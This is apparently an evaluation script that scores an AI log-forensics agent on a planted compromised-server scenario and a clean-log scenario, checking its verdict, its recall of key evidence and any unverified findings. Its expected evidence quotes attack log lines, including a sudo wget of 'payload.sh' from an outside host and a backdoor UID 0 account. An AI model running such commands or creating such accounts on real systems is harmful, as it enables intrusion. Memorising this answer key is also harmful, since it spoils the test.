"""
evaluate.py  --  measures how good (and how honest) the detective is.

Because WE planted the attacks, we know the right answers. This runs the agent
on each scenario and scores:
  - Recall:         did it find the key smoking-gun evidence it should have?
  - Hallucinations: did it report any finding we CAN'T verify in the log?
  - Clean-log test: on a normal log, did it correctly invent NOTHING?

Heads up: this runs the full AI agent once per scenario, so on CPU it takes a
few minutes. That's normal -- let it think.
"""

import json
from pathlib import Path

from agent import run_investigation

HERE = Path(__file__).parent

SCENARIOS = [
    {
        "name": "Compromised server (known break-in)",
        "log": HERE / "sample_logs" / "auth.log",
        "expected_verdict": "compromised",
        # The smoking-gun lines the detective MUST surface:
        "key_evidence": [
            "Accepted password for admin from 203.0.113.45",
            "COMMAND=/usr/bin/wget http://203.0.113.45/payload.sh",
            "new user: name=support, UID=0",
        ],
    },
    {
        "name": "Clean server (no break-in)",
        "log": HERE / "sample_logs" / "clean.log",
        "expected_verdict": "clean",
        "key_evidence": [],  # there is nothing real to find
    },
]


def _norm(s):
    return " ".join(str(s).split())


def score_scenario(scenario):
    print("\n" + "#" * 72)
    print("SCENARIO:", scenario["name"])
    print("#" * 72)

    report, _audit = run_investigation(log_path=scenario["log"])

    # Collect every VERIFIED evidence line, and count UNVERIFIED findings (lies).
    verified_lines = []
    hallucinations = 0
    for f in report.get("findings", []):
        if f.get("verified"):
            verified_lines += [_norm(c["line"]) for c in f.get("checked_evidence", [])]
        else:
            hallucinations += 1

    # Recall: how many of the must-find smoking guns did it actually surface?
    found = [k for k in scenario["key_evidence"]
             if any(_norm(k) in vl for vl in verified_lines)]
    missed = [k for k in scenario["key_evidence"] if k not in found]
    total = len(scenario["key_evidence"])
    recall = (len(found) / total * 100) if total else 100.0

    verdict = report.get("verdict", "unknown")
    verdict_ok = verdict == scenario["expected_verdict"]

    print(f"\n  Verdict: '{verdict}'  (expected '{scenario['expected_verdict']}')  -> "
          f"{'PASS' if verdict_ok else 'FAIL'}")
    print(f"  Recall (key evidence found): {len(found)}/{total}  ({recall:.0f}%)")
    for m in missed:
        print("    MISSED:", m)
    print(f"  Hallucinations caught (unverified findings): {hallucinations}")

    return {
        "scenario": scenario["name"],
        "verdict": verdict,
        "expected_verdict": scenario["expected_verdict"],
        "verdict_correct": verdict_ok,
        "recall_percent": round(recall),
        "found": found,
        "missed": missed,
        "hallucinations": hallucinations,
    }


if __name__ == "__main__":
    results = [score_scenario(s) for s in SCENARIOS]

    out = HERE / "output"
    out.mkdir(exist_ok=True)
    (out / "accuracy_report.json").write_text(json.dumps(results, indent=2), encoding="utf-8")

    print("\n" + "=" * 72)
    print("ACCURACY REPORT  (saved to output/accuracy_report.json)")
    print("=" * 72)
    for r in results:
        print(f"\n{r['scenario']}")
        print(f"  verdict: {r['verdict']} ({'correct' if r['verdict_correct'] else 'WRONG'})"
              f"   recall: {r['recall_percent']}%   hallucinations: {r['hallucinations']}")
